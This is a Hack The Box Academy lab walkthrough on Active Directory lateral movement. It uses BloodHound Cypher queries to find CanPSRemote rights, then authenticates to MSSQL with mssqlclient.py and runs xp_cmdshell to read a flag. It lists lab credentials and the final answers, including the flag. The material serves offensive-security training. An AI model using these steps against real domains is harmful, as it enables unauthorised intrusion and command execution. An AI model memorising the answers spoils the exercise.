### Summary of HTB Academy Lab Solutions

#### **Lab Environment Details**
- **Target IP**: `10.129.149.107`
- **RDP Credentials**: `htb-student:Academy_student_AD!`
- **Linux Attack Host**: `172.16.5.225` (SSH: `htb-student:HTB_@cademy_stdnt!`)

### **Question 1: "What other user in the domain has CanPSRemote rights to a host?"**

#### **Solution Steps**
1. **RDP Connection**:
   ```bash
   xfreerdp /v:10.129.149.107 /u:htb-student /p:Academy_student_AD!
   ```

2. **SharpHound Data Collection**:
   ```powershell
   cd C:\Tools\
   .\SharpHound.exe
   ```

3. **BloodHound Analysis**:
   ```powershell
   cd .\BloodHound-GUI\
   .\BloodHound.exe
   ```
   
4. **Cypher Query Execution**:
   ```cypher
   MATCH p1=shortestPath((u1:User)-[r1:MemberOf*1..]->(g1:Group)) 
   MATCH p2=(u1)-[:CanPSRemote*1..]->(c:Computer) 
   RETURN p2
   ```

**Lab Result**: The query reveals that **bdavis** has CanPSRemote rights to a host.

**Answer**: `bdavis`

### **Question 2: "What host can this user access via WinRM? (just the computer name)"**

#### **Solution Steps**
- Use BloodHound session and Cypher query from Question 1:
   ```cypher
   MATCH p1=shortestPath((u1:User)-[r1:MemberOf*1..]->(g1:Group)) 
   MATCH p2=(u1)-[:CanPSRemote*1..]->(c:Computer) 
   RETURN p2
   ```

**Analysis**: Examining the graph visualization or query results shows that **bdavis** has CanPSRemote access to **ACADEMY-EA-DC01**.

**Answer**: `ACADEMY-EA-DC01`

### **Question 3: "Leverage SQLAdmin rights to authenticate to the ACADEMY-EA-DB01 host (172.16.5.150). Submit the contents of the flag at C:\Users\damundsen\Desktop\flag.txt."**

#### **Solution Steps**
1. **SSH to Linux Attack Host**:
   ```powershell
   ssh htb-student@172.16.5.225
   ```

2. **SQL Server Authentication**:
   ```bash
   mssqlclient.py INLANEFREIGHT/DAMUNDSEN@172.16.5.150 -windows-auth
   ```

3. **Enable xp_cmdshell and Execute Commands**:
   ```sql
   -- Enable xp_cmdshell (using built-in mssqlclient command)
   SQL> enable_xp_cmdshell

   -- Read the flag file
   SQL> xp_cmdshell type C:\\Users\\damundsen\\Desktop\\flag.txt
   ```

**Lab Result**: The query reveals that the contents of `C:\Users\damundsen\Desktop\flag.txt` is `1m_the_sQl_@dm1n_n0w!`.

**Answer**: `1m_the_sQl_@dm1n_n0w!`

### **Key Takeaways**

#### **Technical Mastery Achieved**
- BloodHound Proficiency: Advanced Cypher queries for privilege discovery
- WinRM Exploitation: Multiple methods for PowerShell remoting abuse
- SQL Server Compromise: Complete administrative access via xp_cmdshell
- Lateral Movement: Systematic approach to expanding domain access

#### **Professional Skills Developed**
- Graph Database Analysis: Understanding relationship-based attack paths
- Multi-Platform Operations: Seamless Linux/Windows tool integration
- Service-Specific Exploitation: SQL Server administrative abuse
- Detection Awareness: Understanding defensive signatures and countermeasures

### **Attack Chain Mastery**
```
Credential Extraction → Privilege Mapping → Lateral Movement → Data Exfiltration
   (DCSync Results)     (BloodHound)      (WinRM/SQL)       (Flag Capture)
```

#### **Defensive Insights**
- Monitoring Requirements: WinRM, SQL Server, and privileged account activity
- Preventive Measures: Service hardening, privilege minimization, network segmentation
- Detection Strategies: Behavioral analysis, unusual authentication patterns
- Response Procedures: Incident containment for privileged access abuse

**Complete lateral movement and privilege expansion mastery achieved - from domain compromise through privileged access discovery to multi-service exploitation - representing advanced Active Directory penetration testing capabilities for enterprise environments!**

---